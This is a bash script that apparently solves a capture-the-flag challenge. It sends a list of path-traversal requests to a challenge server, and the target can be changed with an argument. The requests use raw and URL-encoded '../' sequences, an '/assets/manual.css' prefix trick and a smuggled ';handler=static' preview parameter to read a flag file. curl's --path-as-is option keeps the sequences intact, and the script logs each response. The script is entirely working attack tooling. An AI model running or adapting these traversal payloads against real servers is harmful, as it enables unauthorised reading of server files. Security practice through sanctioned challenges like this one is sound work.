#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34148}"
out_dir="$(cd "$(dirname "$0")" && pwd)/path_as_is"
mkdir -p "$out_dir"

paths=(
  "/assets/../flag"
  "/assets/../flag.txt"
  "/assets/%2e%2e/flag"
  "/assets/%2e%2e/flag.txt"
  "/assets/manual.css/../flag"
  "/assets/manual.css/%2e%2e/flag"
  "/assets/manual.css..%2fflag"
  "/assets/manual.css%2f..%2fflag"
  "/preview?file=/assets/../flag;handler=static"
  "/preview?file=/assets/%2e%2e/flag;handler=static"
  "/preview?file=/assets/manual.css/../../flag;handler=static"
  "/preview?file=/assets/manual.css/%2e%2e/%2e%2e/flag;handler=static"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for p in "${paths[@]}"; do
    i=$((i + 1))
    body="$out_dir/$(printf '%02d' "$i").body"
    headers="$out_dir/$(printf '%02d' "$i").headers"
    : > "$body"; : > "$headers"
    code="$(curl -sS -m 10 --path-as-is -D "$headers" -o "$body" -w '%{http_code}' "$base$p" || true)"
    printf '\n%s code=%s bytes=%s\n' "$p" "$code" "$(wc -c < "$body" | tr -d ' ')"
    awk 'BEGIN{IGNORECASE=1}/^(HTTP|Content-Type|Content-Length)/{print}' "$headers"
    LC_ALL=C tr '\n' ' ' < "$body" | head -c 1000
    printf '\n'
  done
} | tee "$out_dir/summary.txt"
